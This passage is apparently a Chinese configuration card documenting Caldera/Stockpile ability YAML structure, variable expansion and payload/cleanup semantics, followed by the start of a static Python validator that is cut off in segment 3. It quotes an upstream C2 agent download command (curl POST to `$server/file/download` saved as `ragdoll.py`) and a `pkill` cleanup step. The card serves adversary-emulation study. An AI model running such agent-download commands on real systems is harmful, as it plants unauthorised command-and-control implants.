# Stockpile ability YAML 与 payload 配置（R-C2X-89）
语言/运行时：YAML（配置格式；附带 Python 3.10+ 标准库校验与展开辅助脚本） ｜ 平台与架构：按 ability 的 `platforms` 键声明（示例 `darwin`/`linux` 的 `sh` executor；Caldera 4.x 服务端 Linux/Windows） ｜ 依赖与版本：Caldera 4.x + Stockpile 插件（Python 3.10+；库内归档 Caldera 提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b`、Stockpile 提交 `996ec41cd1c5d1c7cc09e620fc55dabe5aefd9cc`，Stockpile `VERSION.txt` 为 `2.9.0-70f4d5475f63faec164aeaf9f49d8ad7`） ｜ 前提与权限：仅本地隔离靶场与测试目标；命令与 `cleanup` 均不指向真实主机；只需读写靶场专用 ability 目录与自建本地测试服务，不需要真实 C2 凭据 ｜ 动作：对照 `Ragdoll` ability 与 `c_ability.py`/`stockpile_svc.py`/`c_agent.py` 核对必填与可选键、`#{}` 变量展开、`payloads`/`uploads` 下载语义与 `cleanup` 反向动作，生成本地最小示例并静态校验、解析观测面 ｜ 占位符：`<ABILITY_ID>`、`<ABILITY_NAME>`、`<EXECUTOR>`、`<PAYLOAD_FILE>`、`<CLEANUP_CMD>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<C2_HOST>`、`<C2_PORT>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md) 的需求行 R-C2X-89，面向防守方与学习者，说明 Caldera 4.x + Stockpile 插件中 ability YAML 的键结构、`platforms.<platform>.<executor>` 下 `command`/`cleanup` 文本块的语义、可选键的源码依据，以及 `#{}` 占位符在规划与下发阶段的展开路径。核心对照文件是 [Ragdoll ability](../../Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml)、[c_ability.py](../../Caldera/app/objects/c_ability.py)、[stockpile_svc.py](../../Stockpile/app/stockpile_svc.py)、[c_agent.py](../../Caldera/app/objects/c_agent.py)、[planning_svc.py](../../Caldera/app/service/planning_svc.py) 与 [base_planning_svc.py](../../Caldera/app/utility/base_planning_svc.py)。

卡内示例只使用本机回环地址 `127.0.0.1:8888`、本地自建测试服务路径 `/file/download` 与 `/weather`、测试脚本名和尖括号占位符；不写真实域名、公网 IP、密钥、令牌或外部服务地址。上游 `Ragdoll` 文件含 `pip install requests beautifulsoup4` 等外部依赖安装动作，本卡**不复制其可执行命令到最小示例**，而是用本地测试脚本与 `<PAYLOAD_FILE>` 替代，并明确标注上游原文与项目补写的边界。

交付物是一张配置卡加一个可拼接的单文件 Python 3.10+ 辅助脚本 `ability_check.py`：它只做静态 YAML 子集解析、键与类型校验、最小本地 YAML 渲染、`#{}` 展开模拟和观测量提取，不联网、不执行 ability 命令、不启动 Caldera、不调用 `pkill` 或 `curl`。配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02），卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」，写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。本机未安装、启动或运行 Caldera、Stockpile 与该辅助脚本，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **Stockpile 源文件形状与核心 `AbilitySchema` 不是同一层**。[c_ability.py](../../Caldera/app/objects/c_ability.py) 第 14–46 行的 `AbilitySchema` 接受 `ability_id`（`@ma.pre_load fix_id` 把输入 `id` 改名为 `ability_id`）、`tactic`、`technique_name`、`technique_id`、`name`、`description`、`executors`、`requirements`、`privilege`、`repeatable`、`buckets`、`additional_info`、`access`、`singleton`、`plugin`、`delete_payload`；`unknown = ma.EXCLUDE` 静默丢弃未知键，`@ma.post_load build_ability` 还把键 `technique` 直接改成 `technique_name`。而 Stockpile 源文件（如 `Ragdoll`）使用 `technique: {attack_id, name}` 与 `platforms: {<platform>: {<executor>: {command, cleanup}}}` 两段嵌套结构；它们由 Stockpile 能力加载层先转换成 `Executor` 对象列表再交给核心 schema（Stockpile 的导出/落库视图可见 `executors:` 列表写法，如 [fbde845d…yml](../../Stockpile/data/abilities/persistence/fbde845d-6c6c-4a46-9501-be18c3425e43.yml) 的 `name`/`platform`/`command`/`cleanup`/`payloads`/`uploads`/`timeout`/`parsers`）。因此写 ability 文件时要按**插件源文件形状**写 `platforms` 与 `technique.attack_id`，不要用 `technique_name`/`technique_id` 直接替代，否则 `technique.attack_id` 不会出现在报告与 ATT&CK 回填字段中。
2. **必填顶层键与 executor 映射**。`id` 必须是唯一 UUID（Stockpile 用文件名 UUID 与 `id` 对应，adversary 的 `atomic_ordering`、`agents.yml` 的 `bootstrap_abilities`/`deployments` 都按它引用）；`name`、`description`、`tactic`、`technique.attack_id`、`technique.name`、`platforms` 共同构成可被检索与展示的最小能力。`Ability.add_executor`（[c_ability.py](../../Caldera/app/objects/c_ability.py) 第 155–169 行）以 `(executor.name, executor.platform)` 为 `OrderedDict` 键，重复键先删后加；`find_executors(names, platform)`（第 128–153 行）只按 agent 上报的 `executors` 顺序与 `platform` 取首个匹配项。写错平台大小写或 executor 名（如把 `sh` 写成 `shell`）会让该能力对该 agent 不可见，`planning_svc._generate_links`（[planning_svc.py](../../Caldera/app/service/planning_svc.py) 第 350–359 行）在 `executor` 为空时直接跳过。
3. **`command` 与 `cleanup` 是两个独立文本块，执行时机与变量上下文不同**。`command` 生成 link 时经 `self.encode_string(executor.test)` 写入 `link.command`（[planning_svc.py](../../Caldera/app/service/planning_svc.py) 第 355–358 行），`executor.test` 即模板命令；`cleanup` 在 `_generate_cleanup_links`（第 362–389 行）中从 `operation.chain` 逐条取 `link.executor.cleanup`（核心 schema 侧为字符串列表，源文件块标量由加载层转为列表），对每条调用 `agent.replace(self.encode_string(cleanup), file_svc=...)` 与 `_build_single_test_variant(decoded_cmd, link.used, ...)`，按编码后命令去重，生成 `cleanup=1`、`jitter=2` 的反向 link。关键易错点：cleanup 使用**原 link 的 `used` 事实**而非重新采集；`pkill -f <AGENT_NAME>` 这类宽匹配会误杀命令行含该串的其他进程；上游 `Ragdoll` 的 `cleanup` 只杀进程，不删除落盘的 `ragdoll.py`。
4. **`#{...}` 三级展开顺序与保留变量**。`Agent.replace`（[c_agent.py](../../Caldera/app/objects/c_agent.py) 第 252–261 行）先 `b64decode(encoded_cmd).decode('utf-8', errors='ignore').replace('\n', '')`，再依次替换 `RESERVED`（第 79–81 行）：`#{server}`、`#{group}`、`#{paw}`、`#{location}`、`#{exe_name}`、`#{upstream_dest}`，最后 `_replace_payload_data` 仅对 `#{payload:<uuid4>}` 用 `file_svc.get_payload_name_from_uuid` 换成显示文件名。此后 `BasePlanningService.add_test_variants`（[base_planning_svc.py](../../Caldera/app/utility/base_planning_svc.py) 第 95–108 行）用 `re_variable = re.compile(r'#{(.*?)}', re.DOTALL)` 找变量，凡注册为全局变量的（如 `app.contact.http`、`app.contact.html`，由全局 owner 的 `is_global_variable` 判定）不按事实裁剪，其余按 operation facts 展开；`_build_single_test_variant`（第 226–243 行）用 `re.sub` 按 `var.trait` 替换。结论：`#{app.contact.http}` 与 `#{app.contact.html}` 属于 Caldera 配置全局变量（[default.yml](../../Caldera/conf/default.yml) 第 14–15 行示例 `http://0.0.0.0:8888` 与 `/weather`），**不是** shell 变量；`$server#{app.contact.html}` 的拼接依赖前者不带末尾 `/`、后者以 `/` 开头，隔离靶场应把 `app.contact.http` 改为 `http://127.0.0.1:8888`。
5. **payload 下载与 `stockpile_svc.dynamically_compile`**。上游 `Ragdoll` 的 `curl -s -X POST -H "file:ragdoll.py" -H "platform:linux" $server/file/download > ragdoll.py` 走 Caldera `POST /file/download` 接口：请求头 `file` 指定目标文件名、`platform` 指定平台。对 Go 源码载荷，[stockpile_svc.py](../../Stockpile/app/stockpile_svc.py) 第 22–28 行 `dynamically_compile(headers)` 取出 `file`/`platform`，调用 `file_svc.find_file_path(name)` 与 `file_svc.compile_go(platform, output, file_path)`，输出 `plugins/%s/data/payloads/%s-%s`，返回 `<name>-<platform>` 作为下载名；`load_c2_config`（第 30–35 行）则读目录内 `*.yml` 并按 `name` 建 C2 配置字典。可选键 `payloads`/`uploads` 在 executor 层声明附件与上传，配合 `Instruction` 下发与 `#{payload:<uuid>}` 替换；卡内只做静态字段核对，不提供真实载荷二进制或下载服务实现。
6. **可选键的源码依据与默认值**。`c_ability.py` 第 64–89 行 `Ability.__init__` 给出 `requirements=[]`、`privilege=None`、`repeatable=False`、`buckets=[]`、`singleton=False`、`plugin=''`、`delete_payload=True`；未知键并入 `additional_info` 并可通过 `__getattr__` 访问，`Ability.store`（第 97–120 行）按 `ability_id` 覆盖已有对象并在同名冲突时给第二个名称追加 `" (2)"`。`RequirementSchema`（[c_requirement.py](../../Caldera/app/objects/secondclass/c_requirement.py) 第 6–13 行）要求 `module` 与 `relationship_match`；`Link.parse`（[c_link.py](../../Caldera/app/objects/secondclass/c_link.py) 第 196–214 行）只在 `status == 0` 时逐条遍历 `self.executor.parsers`，解析器返回 `PARSER_SIGNALS_FAILURE` 会把 link 置为 `ERROR`。`timeout` 属 executor 层字段（导出示例 `timeout: 60`），`delete_payload` 在 `contact_svc._get_instructions` 转成指令时下发，控制 agent 执行后是否删除已投递载荷。未归档的 `ExecutorSchema` 与 Stockpile 加载器细节以实际部署版本源码为准；本卡校准依据为库内归档的 `c_ability.py`、`c_link.py`、`c_requirement.py`、`c_agent.py`、`planning_svc.py` 与 Stockpile YAML 样例。
7. **清洗、权限与离线边界**。上游 `Ragdoll` 使用 `pip install` 拉取第三方包，离线靶场必然失败且在 shell 历史、包管理器日志与代理日志中留痕；本卡最小示例改为仅从 `127.0.0.1` 自建服务拉取本地测试脚本，不安装外部包。示例 `cleanup` 默认 `pkill -f cskf-lab-agent`（由 `<CLEANUP_CMD>` 注入），只对应隔离靶场测试进程名；任何把 `<CLEANUP_CMD>` 指向真实主机或宽泛进程名的写法都不符合本卡边界。

## 配置、占位符与日志

本卡只用 D02 第 2 节的 `<CONFIG_FILE>`、`<LOG_LEVEL>`、`<C2_HOST>`、`<C2_PORT>` 四项固定占位符，以及五张清单行要求的卡片专有占位符（按 D02 第 7.2 节约定，卡片专有项在本卡声明；不扩展 D02 全局表）。四层注入顺序统一为：命令行 > `CSKF_<NAME>` > JSON 字段 `<name>` > 编译期/程序默认；`<AUTH_TOKEN>` 本卡不使用，也不出现在 JSON 示例中。

| 占位符 | 来源与类型（D02） | JSON 字段 | 环境变量 | 命令行参数 | 本卡用途与隔离靶场取值 |
| --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | D02 2.4，path，默认 `./cskf.json` | —（入口） | `CSKF_CONFIG` | `--config` | 辅助脚本配置入口；显式指定但不存在退出 1（`E_ARG`） |
| `<LOG_LEVEL>` | D02 2.4，enum，默认 `INFO` | `log_level` | `CSKF_LOG_LEVEL` | `--log-level` | 过滤 `DEBUG`/`INFO`/`WARN`/`ERROR` 日志，低于阈值不写 |
| `<C2_HOST>` | D02 2.2，host，默认 `127.0.0.1` | `contact_host`（本卡字段名） | `CSKF_CONTACT_HOST` | `--contact-host` | 构造 `app.contact.http` 的主机部分，仅允许回环地址 |
| `<C2_PORT>` | D02 2.2，uint16，默认 `8443`（Caldera 上游默认 8888，本卡示例取 8888） | `contact_port`（本卡字段名） | `CSKF_CONTACT_PORT` | `--contact-port` | 构造 `app.contact.http` 的端口部分，1–65535 |
| `<ABILITY_ID>` | 卡片专有，UUID4 | `ability_id` | `CSKF_ABILITY_ID` | `--ability-id` | 渲染 ability 的 `id`；示例 `00000000-0000-4000-8000-000000000089` |
| `<ABILITY_NAME>` | 卡片专有，string | `ability_name` | `CSKF_ABILITY_NAME` | `--ability-name` | 渲染 ability 的 `name`；示例 `cskf-lab-html-contact` |
| `<EXECUTOR>` | 卡片专有，enum `sh`/`psh`/`cmd`/`python` | `executor` | `CSKF_EXECUTOR` | `--executor` | 决定 `platforms.<platform>.<EXECUTOR>` 键；示例 `sh` |
| `<PAYLOAD_FILE>` | 卡片专有，path 基名（不含 `/` 与 `..`） | `payload_file` | `CSKF_PAYLOAD_FILE` | `--payload-file` | `/file/download` 落盘文件名与 `file` 请求头；示例 `cskf-lab-agent.py` |
| `<CLEANUP_CMD>` | 卡片专有，string，≤256 字符 | `cleanup_cmd` | `CSKF_CLEANUP_CMD` | `--cleanup-cmd` | 写入 `cleanup` 文本块的反向动作；示例 `pkill -f cskf-lab-agent` |

目录与字段边界：`platform`、`tactic`、`technique_id`、`technique_name`、`contact_html`、`timeout`、`repeatable`、`delete_payload` 为辅助脚本的 JSON/命令行配置项，沿用 `CSKF_<字段大写>` 命名，不新增 D02 全局占位符。`<C2_HOST>`/`<C2_PORT>` 在本卡映射到 `contact_host`/`contact_port`，只用于生成 `http://127.0.0.1:<port>` 形式的本机测试基址；Caldera 自身的 `app.contact.http` 与 `app.contact.html` 在渲染出的 YAML 中仍保留 `#{app.contact.http}`、`#{app.contact.html}` 形式，交由 Caldera 运行时展开。

隔离靶场 `cskf.json` 示例（合法 JSON，无注释与尾随逗号，不含真实令牌、凭据与主机信息）：

```json
{
  "log_level": "INFO",
  "contact_host": "127.0.0.1",
  "contact_port": 8888,
  "contact_html": "/weather",
  "ability_id": "00000000-0000-4000-8000-000000000089",
  "ability_name": "cskf-lab-html-contact",
  "platform": "linux",
  "executor": "sh",
  "payload_file": "cskf-lab-agent.py",
  "cleanup_cmd": "pkill -f cskf-lab-agent",
  "tactic": "command-and-control",
  "technique_id": "T1071.001",
  "technique_name": "Application Layer Protocol: Web Protocols",
  "timeout": 60,
  "repeatable": false,
  "delete_payload": true
}
```
条件：仅在隔离靶场临时目录使用；`<CONFIG_FILE>` 路径由 `--config` > `CSKF_CONFIG` > `./cskf.json` 解析，默认路径不存在时跳过文件层，显式指定但不存在退 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、顶层非对象退 3（`E_JSON`）。
检测/噪声：读取配置不产生目标侧改动；`config.loaded` 只记合并后的日志级别、平台与 executor 标记，不打印配置全文、命令原文或路径展开结果。

辅助脚本按 D02 第 4 节向 `stderr` 写 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `abilitycheck`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.loaded`、`ability.checked`、`ability.rendered`、`placeholder.expanded`、`selftest.begin`、`selftest.ok`、`fatal`。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"abilitycheck","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO platform=linux executor=sh"}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"abilitycheck","event":"ability.checked","session_id":"","task_id":"","rc":0,"msg":"ability validated: id=00000000-0000-4000-8000-000000000089 executors=1 downloads=1 cleanup=1","bytes":512}
{"ts":"2026-12-22T08:00:00.138Z","level":"INFO","component":"abilitycheck","event":"ability.rendered","session_id":"","task_id":"","rc":0,"msg":"minimal local ability YAML rendered","bytes":640}
{"ts":"2026-12-22T08:00:00.145Z","level":"INFO","component":"abilitycheck","event":"selftest.ok","session_id":"","task_id":"","rc":0,"msg":"selftest passed 14/14"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是辅助脚本自产记录，不是 Caldera 或 EDR 遥测；`msg` 只含事件计数、ID 与标记，不含命令、载荷内容、`pkill` 目标或真实地址。

| 退出码 | 短码 | 触发场景（辅助脚本实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部通过；`--check`/`--render`/`--expand` 成功 |
| 1 | `E_ARG` | 未知参数或缺值；显式 `--config` 不存在或不可读；`log_level` 非枚举、`contact_port` 越界、`ability_id` 非法 UUID4、`payload_file` 含路径分隔符或 `..`、`timeout` 非 1–3600；输入文件路径不存在 |
| 2 | `E_INTERNAL` | 未预期的标准异常或文件读取的系统级非权限错误 |
| 3 | `E_JSON` / `E_VERIFY` | 配置文件或 ability YAML 非 UTF-8、含 BOM、语法错误、顶层非对象（`E_JSON`）；字段类型不符、缺必填键、`technique.attack_id` 格式非法、`command`/`cleanup` 为空、块标量指示符不支持、缩进含 Tab、渲染产物自检失败、残留 `<...>` 卡片占位符（`E_VERIFY`） |
| 4 | `E_PERM` | 读取配置、ability 文件或写入 `--render -o` 输出路径被拒（`PermissionError`） |

构建：`python -m py_compile ability_check.py`（Python 3.10+，仅标准库；不生成提交产物，`__pycache__` 用完删除）。

校验：`python ability_check.py --selftest && python ability_check.py --check ../../Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml && python ability_check.py --render -o cskf-lab-ability.yml && python ability_check.py --check cskf-lab-ability.yml`（仅静态解析与校验，不启动 Caldera、不执行命令；`cskf-lab-ability.yml` 属临时靶场产物，用完删除）。

## 代码单元

`ability_check.py` 按职责分为 10 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得完整可运行的 `ability_check.py`。脚本不解析完整 YAML 1.2 规范，只覆盖 Stockpile ability 文件使用的「顶层列表 + 嵌套映射 + `|` 块标量 + 标量字面量」子集，并显式拒绝 Tab 缩进与不支持的块标量指示符。

### 1. 文件头、常量与受控错误类型

本段给出 `ability_check.py` 的导入、D02 退出码常量、Stockpile ability 必填/可选键集合、`Agent.RESERVED` 保留变量表与隔离靶场默认值 `DEFAULT_CFG`。`CardError` 把退出码与短码带到 `main` 统一写 `fatal` 日志；所有默认值只用于 `127.0.0.1` 靶场，不含真实资产。

```python
# ability_check.py 第 1/10 段：文件头、常量与受控错误类型
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Stockpile ability YAML 静态校验、最小示例渲染与 #{} 展开模拟（R-C2X-89）。
输入：cskf.json（D02 四层配置）与 Stockpile 形状 ability YAML 文件。
输出：stdout 上的校验/渲染摘要；stderr 上 D02 第 4 节 JSON Lines 日志。
边界：只做静态解析与文本替换，不联网、不执行 ability 命令、不启动 Caldera。
依赖：Python 3.10+ 标准库；退出码 0–4 按 D02 第 5.1 节。
"""
import argparse
import json
import re
import sys
from datetime import datetime, timezone
from pathlib import Path

# D02 第 5.1 节进程退出码：0 成功、1 参数错误、2 内部/网络、3 校验失败、4 权限不足。
EXIT_OK, EXIT_ARG, EXIT_INTERNAL, EXIT_VERIFY, EXIT_PERM = 0, 1, 2, 3, 4
COMPONENT = "abilitycheck"          # D02 第 4.1 节：同一张卡内组件短名保持一致。
MAX_FILE_BYTES = 1048576            # D02 配置上限 1 MiB，YAML 输入同样按此限制防止误读大文件。
LOG_LEVELS = ("DEBUG", "INFO", "WARN", "ERROR")
LOG_RANK = {name: i for i, name in enumerate(LOG_LEVELS)}
g_log_level = LOG_RANK["INFO"]      # 运行期由四层配置覆盖；低于该级别不写日志。

# Stockpile 源文件形状的必填顶层键；id 与 technique.attack_id 在报告与引用链中不可缺省。
REQUIRED_TOP_KEYS = ("id", "name", "description", "tactic", "technique", "platforms")
REQUIRED_TECHNIQUE_KEYS = ("attack_id", "name")
REQUIRED_EXEC_KEYS = ("command", "cleanup")
# 可选顶层键按 c_ability.py AbilitySchema 与 Stockpile 样例核对；未知键并入 additional_info。
OPTIONAL_TOP_KEYS = (
    "requirements", "payloads", "uploads", "parsers", "timeout", "repeatable",
    "delete_payload", "privilege", "buckets", "singleton", "plugin", "access",
    "additional_info",
)
# 可选 executor 键按导出 ability 样例（fbde845d…yml）与 Executor 字段核对。
OPTIONAL_EXEC_KEYS = (
    "payloads", "uploads", "parsers", "timeout", "code", "language",
    "build_target", "variations", "additional_info",
)
# c_agent.py 第 79–81 行 Agent.RESERVED 的文本形式，replace 按此顺序替换。
RESERVED_VARS = ("#{server}", "#{group}", "#{paw}", "#{location}",
                 "#{exe_name}", "#{upstream_dest}")
GLOBAL_VARS = ("app.contact.http", "app.contact.html", "app.contact.dns.domain")
VAR_RE = re.compile(r"#\{([^{}]+)\}")                # base_planning_svc.py 第 17 行的同形变量正则。
PAYLOAD_UUID_RE = re.compile(r"#\{payload:([0-9a-fA-F-]{36})\}")
ATTACK_ID_RE = re.compile(r"^T\d{4}(\.\d{3})?$")
CARD_PLACEHOLDER_RE = re.compile(r"<[A-Z][A-Z0-9_]*>")
UUID4_RE = re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$")

# 隔离靶场默认值：127.0.0.1 与 cskf-lab-* 仅为占位，不写真实 C2、凭据或他人主机。
DEFAULT_CFG = {
    "log_level": "INFO",
    "contact_host": "127.0.0.1",
    "contact_port": 8888,
    "contact_html": "/weather",
    "ability_id": "00000000-0000-4000-8000-000000000089",
    "ability_name": "cskf-lab-html-contact",
    "platform": "linux",
    "executor": "sh",
    "payload_file": "cskf-lab-agent.py",
    "cleanup_cmd": "pkill -f cskf-lab-agent",
    "tactic": "command-and-control",
    "technique_id": "T1071.001",
    "technique_name": "Application Layer Protocol: Web Protocols",
    "timeout": 60,
    "repeatable": False,
    "delete_payload": True,
}


class CardError(Exception):
    """受控异常：code 取 D02 退出码 0–4，short 取 D02 短码，detail 仅写入 fatal 日志的 err 字段。"""
    def __init__(self, code, short, detail):
        super().__init__(detail)
        self.code = code
        self.short = short
        self.detail = detail


class HelpRequested(Exception):
    """内部控制流：--help 由 parse_args 抛出，main 打印用法后以 E_OK 退出。"""
```
条件：见卡头前提；Python 3.10+ 标准库即可运行，不需要 PyYAML、aiohttp 或 Caldera 安装。
检测/噪声：无独立行为，随主流程（配置合并、校验、渲染）触发；本段只有导入与静态常量，不产生文件、网络或进程事件。

### 2. JSON Lines 日志与四层配置合并

本段实现 D02 第 4 节的 `emit_log`、命令行解析与四层配置合并 `load_config`。合并顺序为命令行 > `CSKF_*` 环境变量 > `./cskf.json` 字段 > `DEFAULT_CFG`，并在合并后校验类型与范围；显式指定的配置文件不存在退 1，JSON 语法/BOM/非 UTF-8 退 3。

```python
# ability_check.py 第 2/10 段：JSON Lines 日志与四层配置合并
def utc_now():
    """返回 D02 第 4.1 节要求的 RFC 3339 UTC 毫秒时间戳（带 Z，不使用本地时区）。"""
    now = datetime.now(timezone.utc)
    return now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"


def emit_log(level, event, rc, msg, err=""):
    """向 stderr 写单条 D02 JSON Lines；低于 g_log_level 时静默，msg 与 err 不换行、不泄露命令原文。"""
    if LOG_RANK[level] < g_log_level:
        return
    record = {
        "ts": utc_now(), "level": level, "component": COMPONENT,
        "event": event, "session_id": "", "task_id": "", "rc": rc,
        "msg": msg.replace("\n", " ")[:256],
    }
    if err:
        record["err"] = err.replace("\n", " ")[:256]
    print(json.dumps(record, ensure_ascii=False, separators=(",", ":")), file=sys.stderr)


class ArgParser(argparse.ArgumentParser):
    """覆盖 argparse 默认错误退出码 2，统一映射到 D02 的 E_ARG(1)。"""
    def error(self, message):
        raise CardError(EXIT_ARG, "E_ARG", message)


def parse_args(argv):
    """解析命令行并返回选项字典；-h/--help 抛 HelpRequested 由 main 统一按 rc=0 处理。"""
    parser = ArgParser(add_help=False, prog="ability_check.py")
    parser.add_argument("-h", "--help", action="store_true")
    parser.add_argument("--selftest", action="store_true", help="只读自检内置样例")
    parser.add_argument("--check", metavar="FILE", help="静态校验 ability YAML 文件")
    parser.add_argument("--render", action="store_true", help="渲染最小本地示例 YAML")
    parser.add_argument("-o", "--output", metavar="FILE", help="渲染输出路径（不指定则写 stdout）")
    parser.add_argument("--expand", metavar="TEXT", help="模拟 Agent.replace + 变量展开")
    parser.add_argument("--fact", action="append", default=[], metavar="TRAIT=VALUE")
    parser.add_argument("--config", metavar="FILE", help="JSON 配置入口，对应 <CONFIG_FILE>")
    for opt, dest in (
        ("--log-level", "log_level"), ("--contact-host", "contact_host"),
        ("--contact-port", "contact_port"), ("--ability-id", "ability_id"),
        ("--ability-name", "ability_name"), ("--platform", "platform"),
        ("--executor", "executor"), ("--payload-file", "payload_file"),
        ("--cleanup-cmd", "cleanup_cmd"), ("--contact-html", "contact_html"),
        ("--timeout", "timeout"),
    ):
        parser.add_argument(opt, dest=dest)
    for flag, dest in (("--repeatable", "repeatable"), ("--delete-payload", "delete_payload")):
        parser.add_argument(flag, dest=dest, action="store_true", default=None)
    ns = parser.parse_args(argv)
    if ns.help:
        raise HelpRequested()
    return vars(ns)


def load_config(cli):
    """按 D02 第 3.2 节合并四层配置并校验；返回合并字典，失败以 CardError 抛出。"""
    cfg = dict(DEFAULT_CFG)
    explicit = bool(cli.get("config") or __import__("os").environ.get("CSKF_CONFIG"))
    cfg_path = Path(cli.get("config") or __import__("os").environ.get("CSKF_CONFIG", "./cskf.json"))
    if explicit and not cfg_path.is_file():
        raise CardError(EXIT_ARG, "E_ARG", "config file not found")
    if cfg_path.is_file():
        try:
            raw = cfg_path.read_bytes()
        except PermissionError:
            raise CardError(EXIT_PERM, "E_PERM", "config read denied")
        except OSError:
            raise CardError(EXIT_ARG, "E_ARG", "config read failed")
        if raw.startswith(b"\xef\xbb\xbf") or len(raw) > MAX_FILE_BYTES:
            raise CardError(EXIT_VERIFY, "E_JSON", "config BOM or oversized")
        try:
            data = json.loads(raw.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            raise CardError(EXIT_VERIFY, "E_JSON", "invalid JSON config")
        if not isinstance(data, dict):
            raise CardError(EXIT_VERIFY, "E_JSON", "config top level must be object")
        for key, value in data.items():
            if key in cfg:
                cfg[key] = value
    # 环境变量层：仅收集 DEFAULT_CFG 中存在的字段，不把任意系统变量并入配置。
    import os
    for key in cfg:
        env_value = os.environ.get("CSKF_" + key.upper())
        if env_value is not None and env_value != "":
            cfg[key] = env_value
    # 命令行层：显式传入的选项覆盖前两层，未提供（None）的项不覆盖。
    for key, value in cli.items():
        if value is not None and key in cfg:
            cfg[key] = value
    # 环境变量与命令行传入的是文本，数字与布尔按 D02 第 3.2 节解析后再校验类型。
    for key in ("contact_port", "timeout"):
        if isinstance(cfg[key], str):
            try:
                cfg[key] = int(cfg[key], 10)
            except ValueError:
                raise CardError(EXIT_VERIFY, "E_VERIFY", key + " is not decimal integer")
    for key in ("repeatable", "delete_payload"):
        if isinstance(cfg[key], str):
            if cfg[key].lower() not in ("true", "false"):
                raise CardError(EXIT_VERIFY, "E_VERIFY", key + " must be bool")
            cfg[key] = cfg[key].lower() == "true"
    validate_config(cfg)
    return cfg


def validate_config(cfg):
    """校验最终合并配置的类型、取值与安全边界；越界或格式错误按 E_ARG/E_VERIFY 退出。"""
    global g_log_level
    if cfg["log_level"] not in LOG_RANK:
        raise CardError(EXIT_ARG, "E_ARG", "invalid log_level")
    g_log_level = LOG_RANK[cfg["log_level"]]
    if cfg["contact_host"] != "127.0.0.1":
        raise CardError(EXIT_ARG, "E_ARG", "contact_host must be loopback 127.0.0.1")
    for key in ("contact_port", "timeout"):
        if isinstance(cfg[key], bool) or not isinstance(cfg[key], int):
            raise CardError(EXIT_VERIFY, "E_VERIFY", key + " must be int")
    if not 1 <= cfg["contact_port"] <= 65535 or not 1 <= cfg["timeout"] <= 3600:
        raise CardError(EXIT_ARG, "E_ARG", "contact_port or timeout out of range")
    if not cfg["contact_html"].startswith("/") or ".." in cfg["contact_html"]:
        raise CardError(EXIT_ARG, "E_ARG", "contact_html must start with /")
    if not isinstance(cfg["ability_id"], str) or not UUID4_RE.match(cfg["ability_id"]):
        raise CardError(EXIT_ARG, "E_ARG", "ability_id must be UUID4")
    name = cfg["payload_file"]
    if not isinstance(name, str) or not name or "/" in name or "\\" in name or ".." in name:
        raise CardError(EXIT_ARG, "E_ARG", "payload_file must be a bare filename")
    for key in ("ability_name", "cleanup_cmd", "platform", "executor", "tactic", "technique_id", "technique_name"):
        if not isinstance(cfg[key], str) or not cfg[key] or len(cfg[key]) > 256:
            raise CardError(EXIT_ARG, "E_ARG", "invalid string field: " + key)
    if cfg["executor"] not in ("sh", "psh", "cmd", "python"):
        raise CardError(EXIT_ARG, "E_ARG", "executor not in allowed set")
```
条件：见卡头前提；`--config` 缺省 `./cskf.json` 不存在时跳过文件层；环境变量按 `CSKF_<字段大写>` 读取，本卡限定 `<C2_HOST>` 只能取回环 `127.0.0.1`。
检测/噪声：`config.loaded` 与 `fatal` 均不输出配置全文、命令内容或凭据；`argparse` 错误统一转为 `E_ARG(1)`，不产生目标侧进程或文件改动。

### 3. YAML 子集词法与标量解析

本段实现 Stockpile ability YAML 的词法扫描与标量解析：跳过空行、注释和文档分隔符，拒绝 Tab 缩进，把双引号/单引号字符串、布尔、整数与 `null` 转成 Python 值。只支持本卡声明的 YAML 子集，遇到不支持的写法按 `E_VERIFY(3)` 拒绝，避免静默误判。

```python
# ability_check.py 第 3/10 段：YAML 子集词法与标量解析
def tokenize_yaml(text):
    """把 YAML 文本切成 (行号, 缩进宽度, 去空白内容) 三元组列表；Tab 缩进与超长行直接拒绝。"""
    if text.startswith("\ufeff") or "\r" in text:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "YAML BOM or CRLF not supported in subset")
    tokens = []
    for lineno, raw in enumerate(text.splitlines(), 1):
        leading = raw[:len(raw) - len(raw.lstrip(" \t"))]
        if "\t" in leading:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"tab indentation at line {lineno}")
        indent = len(raw) - len(raw.lstrip(" "))
        body = raw.strip()
